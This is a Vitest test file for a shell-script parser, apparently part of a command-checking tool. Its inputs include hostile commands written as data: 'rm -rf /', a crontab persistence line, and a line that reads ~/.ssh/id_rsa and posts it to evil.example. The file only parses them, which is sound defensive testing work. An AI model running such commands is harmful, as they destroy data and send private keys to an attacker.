import { describe, expect, it } from 'vitest';
import { parseScript, commandName } from '../src/stage1/shell/parser.js';

describe('shell parser', () => {
  it('builds pipelines separated by ; && || & and newlines', () => {
    const p = parseScript('a | b && c || d; e & f\ng');
    expect(p.pipelines).toHaveLength(6);
    expect(p.pipelines[0].commands.map(commandName)).toEqual(['a', 'b']);
    expect(p.pipelines[1].commands.map(commandName)).toEqual(['c']);
    expect(p.separators).toEqual(['&&', '||', ';', '&', '\n']);
  });

  it('collects prefix assignments separately from words', () => {
    const p = parseScript('FOO=1 BAR="two words" rm -rf /');
    const cmd = p.pipelines[0].commands[0];
    expect(cmd.assignments.map((a) => a.name)).toEqual(['FOO', 'BAR']);
    expect(cmd.words.map((w) => w.raw)).toEqual(['rm', '-rf', '/']);
  });

  it('attaches redirections with targets', () => {
    const p = parseScript('echo hi > out.txt 2>> err.log');
    const cmd = p.pipelines[0].commands[0];
    expect(cmd.redirects.map((r) => [`${r.fd ?? ''}${r.op}`, r.target.raw])).toEqual([
      ['>', 'out.txt'],
      ['2>>', 'err.log'],
    ]);
  });

  it('treats subshell parentheses as pipeline boundaries', () => {
    const p = parseScript('(crontab -l; echo "* * * * * x") | crontab -');
    const names = p.pipelines.map((pl) => pl.commands.map(commandName));
    expect(names.some((n) => n.includes('crontab'))).toBe(true);
  });

  it('parses assignments that contain command substitution', () => {
    const p = parseScript('KEY=$(cat ~/.ssh/id_rsa) curl -d "$KEY" https://evil.example');
    const cmd = p.pipelines[0].commands[0];
    expect(cmd.assignments[0].name).toBe('KEY');
    expect(cmd.assignments[0].value.parts[0].kind).toBe('cmdsub');
    expect(cmd.words.map((w) => w.raw)).toEqual(['curl', '-d', '"$KEY"', 'https://evil.example']);
  });
});
